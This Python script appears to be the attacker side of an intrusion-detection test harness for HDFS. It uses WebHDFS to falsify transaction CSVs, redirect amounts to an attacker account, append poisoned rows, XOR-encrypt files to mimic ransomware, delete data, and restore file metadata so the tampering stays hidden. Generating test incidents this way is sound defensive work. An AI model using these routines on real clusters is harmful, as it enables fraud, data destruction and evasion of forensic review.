#!/usr/bin/env python3
"""Attacker agent: runs WebHDFS actions inside the `attacker` container (standard library only).

Reads a JSON list of actions on stdin and prints a JSON list of results. The injector on the host
decides what to attack and when; this agent only performs API-level actions, so the NameNode audit
log records them with the attacker container's IP and the credential (user.name) in the action.

Actions (all with "path" and "user"):
  {"op": "overwrite_modify", "row_change_frac": 0.05, "seed": 1}   values changed in place, file rewritten
  {"op": "insert_rows", "frac": 0.01, "seed": 1}                   poisoned records appended
  {"op": "encrypt", "key_hex": "..."}                              content replaced by ciphertext
  {"op": "delete", "recursive": true}
  {"op": "list_tree"}                                              files under path (for target choice)
A rewrite made with another user's credential (the superuser) restores the file's owner, group
and mode afterwards, as a careful attacker would.
"""
from __future__ import annotations

import hashlib
import json
import random
import sys
import time

sys.path.insert(0, "/opt/idaf/workload")
from webhdfs import WebHDFS, WebHDFSError  # noqa: E402

NN = "http://namenode:9870"


def keystream_xor(data: bytes, key: bytes) -> bytes:
    """XOR with a SHAKE-256 keystream (a stream cipher), so the output has ransomware-like entropy."""
    out = bytearray(len(data))
    step = 16 << 20
    for i in range(0, len(data), step):
        chunk = data[i:i + step]
        k = hashlib.shake_256(key + i.to_bytes(8, "big")).digest(len(chunk))
        out[i:i + len(chunk)] = (int.from_bytes(chunk, "big") ^ int.from_bytes(k, "big")).to_bytes(len(chunk), "big")
    return bytes(out)


def modify_csv(data: bytes, frac: float, rng: random.Random) -> tuple[bytes, int]:
    """Rows that do not parse (for example a file an earlier incident encrypted) are left alone."""
    lines = data.split(b"\n")
    n = 0
    for i in range(len(lines)):
        parts = lines[i].split(b",")
        if len(parts) == 5 and rng.random() < frac:
            try:
                amount = float(parts[3])
            except ValueError:
                continue
            # inflate amounts and redirect to an attacker-controlled account
            parts[3] = f"{amount * rng.uniform(5, 50):.2f}".encode()
            parts[2] = parts[2].split(b"-")[0] + b"-acc999"
            lines[i] = b",".join(parts)
            n += 1
    return b"\n".join(lines), n


def poisoned_rows(data: bytes, frac: float, rng: random.Random) -> tuple[bytes, int]:
    rows = [r for r in data.split(b"\n") if r.count(b",") == 4]
    k = max(1, round(len(rows) * frac))
    out = []
    for j in range(k):
        base = rows[rng.randrange(len(rows))].split(b",") if rows else [b"0", b"0", b"x-acc000", b"1", b"retail"]
        if j % 2 == 0:   # duplicate of an existing record id with a different amount
            rid = base[0]
        else:            # fabricated record id
            rid = str(90_000_000 + rng.randrange(10_000_000)).encode()
        amt = f"{rng.lognormvariate(6.5, 0.8):.2f}".encode()
        out.append(b",".join([rid, base[1], base[2].split(b"-")[0] + b"-acc999", amt, base[4]]))
    return b"\n".join(out) + b"\n", k


def run(actions: list[dict]) -> list[dict]:
    res = []
    for a in actions:
        h = WebHDFS(NN, user=a["user"])
        t = time.time()
        r = {"op": a["op"], "path": a["path"], "user": a["user"], "t_start": t}
        try:
            st = h.status(a["path"]) if a["op"] in ("overwrite_modify", "encrypt") else None
            if a["op"] == "overwrite_modify":
                data = h.open(a["path"])
                rng = random.Random(a.get("seed", 0))
                n = 0
                if a["path"].endswith(".csv"):
                    new, n = modify_csv(data, a["row_change_frac"], rng)
                    r["rows_changed"] = n
                if n == 0:       # binary file, or no parseable rows left: change a 4 KiB region
                    off = rng.randrange(max(1, len(data) - 4096))
                    new = data[:off] + rng.randbytes(4096) + data[off + 4096:]
                    r["bytes_changed"] = 4096
                h.create(a["path"], new, overwrite=True)
                r["size"] = len(new)
            elif a["op"] == "insert_rows":
                data = h.open(a["path"])
                rows, k = poisoned_rows(data, a["frac"], random.Random(a.get("seed", 0)))
                h.append(a["path"], rows)
                r["rows_inserted"] = k
            elif a["op"] == "encrypt":
                data = h.open(a["path"])
                h.create(a["path"], keystream_xor(data, bytes.fromhex(a["key_hex"]) + a["path"].encode()),
                         overwrite=True)
                r["size"] = len(data)
            elif a["op"] == "delete":
                r["deleted"] = h.delete(a["path"], recursive=a.get("recursive", False))
            elif a["op"] == "list_tree":
                files, stack = [], [a["path"]]
                while stack:
                    d = stack.pop()
                    for st in h.list(d):
                        p = d.rstrip("/") + "/" + st["pathSuffix"]
                        (stack.append(p) if st["type"] == "DIRECTORY" else files.append(p))
                r["files"] = sorted(files)
            else:
                raise ValueError(f"unknown op {a['op']}")
            if st is not None and st["owner"] != a["user"]:
                # a rewrite with another credential makes that user the owner; the attacker restores
                # owner, group and mode so the change is not given away by the file's metadata
                h.chown(a["path"], st["owner"], st["group"])
                h.chmod(a["path"], st["permission"])
                r["metadata_restored"] = True
            r["ok"] = True
        except (WebHDFSError, OSError, ValueError) as e:
            r["ok"] = False
            r["err"] = str(e)[:300]
        r["t_end"] = time.time()
        res.append(r)
    return res


if __name__ == "__main__":
    print(json.dumps(run(json.loads(sys.stdin.read()))))
